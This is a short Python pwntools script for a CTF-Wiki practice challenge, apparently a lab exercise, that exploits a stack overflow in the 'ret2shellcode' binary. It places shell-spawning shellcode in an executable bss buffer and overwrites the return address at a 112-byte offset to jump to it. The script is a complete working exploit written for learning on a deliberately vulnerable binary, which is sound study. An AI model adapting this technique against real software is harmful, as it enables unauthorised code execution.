#!/usr/bin/env python3
"""
实验 2A - ret2shellcode
题目：ret2shellcode-example（CTF-Wiki basic-rop）
原理：bss 段 0x0804a000-0x0804b000 具有 RWX 权限，buf2 位于 0x0804a080。
      先把 shellcode 写入 buf2，再用栈溢出把返回地址改成 buf2。
保护：No canary / NX disabled / RWX segments / No PIE
偏移：返回地址偏移 112 字节
"""
from pwn import *
from common import binary

context.arch = "i386"
context.os = "linux"
context.log_level = "info"

BUF2 = 0x0804A080


def main():
    io = process(binary("ret2shellcode"))
    shellcode = asm(shellcraft.sh())
    log.info("shellcode length = %d", len(shellcode))
    payload = shellcode.ljust(112, b"A") + p32(BUF2)
    io.sendline(payload)
    io.interactive()


if __name__ == "__main__":
    main()
